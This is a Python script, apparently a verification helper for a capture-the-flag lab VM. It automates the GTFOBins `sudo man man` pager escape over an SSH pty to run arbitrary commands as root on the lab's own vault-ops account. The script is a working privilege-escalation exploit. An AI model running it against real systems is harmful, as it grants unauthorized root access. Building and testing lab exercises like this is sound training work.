#!/usr/bin/env python3
"""
Drives the real `sudo man man` -> `!<cmd>` GTFOBins pager escape over an
interactive SSH pty, run INSIDE the guest against vault-ops@localhost.
man-db only ever invokes its configured pager when stdout is a genuine
terminal -- a plain non-interactive `ssh host 'sudo man man'` just dumps
the formatted page straight to stdout and never touches the pager at
all, so this genuinely needs a pty (`ssh -tt`), confirmed directly while
building this box's original Docker image. Adapted near-verbatim from
ctf-orchestrator's own test_phase24_cloudbreak_legendary_fullstack.py,
which proves this exact escape against the real Docker/Kubernetes box.

Usage: man_privesc.py <ssh_password> <command1> [command2 ...]
Prints the full captured pty transcript to stdout.

Observed directly while building this VM: under a loaded/TCG-emulated
host, a single run with multiple `!<cmd>` turns can occasionally come
back with little or no captured output (the idle-read timing getting
thrown off, not a logic bug -- re-running verify.sh immediately after
succeeded cleanly). If this script's output looks truncated or empty,
retry the whole call before assuming the escape itself is broken.
"""
import os
import select
import subprocess
import sys
import time


def read_until_idle(fd: int, idle: float = 1.0, timeout: float = 20.0) -> bytes:
    buf = b""
    deadline = time.time() + timeout
    last_data = time.time()
    while True:
        remaining = deadline - time.time()
        if remaining <= 0:
            break
        ready, _, _ = select.select([fd], [], [], min(0.2, remaining))
        if ready:
            try:
                chunk = os.read(fd, 65536)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
            last_data = time.time()
        elif time.time() - last_data >= idle:
            break
    return buf


def main() -> None:
    password = sys.argv[1]
    commands = sys.argv[2:]
    proc = subprocess.Popen(
        [
            "sshpass", "-p", password, "ssh", "-tt",
            "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
            "-o", "ConnectTimeout=10",
            "vault-ops@localhost",
        ],
        stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
        bufsize=0,
    )
    out = b""
    try:
        out += read_until_idle(proc.stdout.fileno(), timeout=25.0)
        proc.stdin.write(b"sudo man man\n")
        proc.stdin.flush()
        out += read_until_idle(proc.stdout.fileno(), timeout=25.0)
        for cmd in commands:
            proc.stdin.write(f"!{cmd}\n".encode())
            proc.stdin.flush()
            out += read_until_idle(proc.stdout.fileno(), timeout=25.0)
            proc.stdin.write(b"\n")  # dismiss the pager's "(press RETURN)" prompt
            proc.stdin.flush()
            out += read_until_idle(proc.stdout.fileno(), timeout=25.0)
        proc.stdin.write(b"q\n")
        proc.stdin.flush()
        out += read_until_idle(proc.stdout.fileno(), timeout=25.0)
        proc.stdin.write(b"exit\n")
        proc.stdin.flush()
        out += read_until_idle(proc.stdout.fileno(), timeout=5.0)
    finally:
        try:
            proc.stdin.close()
        except Exception:
            pass
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except Exception:
            proc.kill()
    sys.stdout.buffer.write(out)


if __name__ == "__main__":
    main()
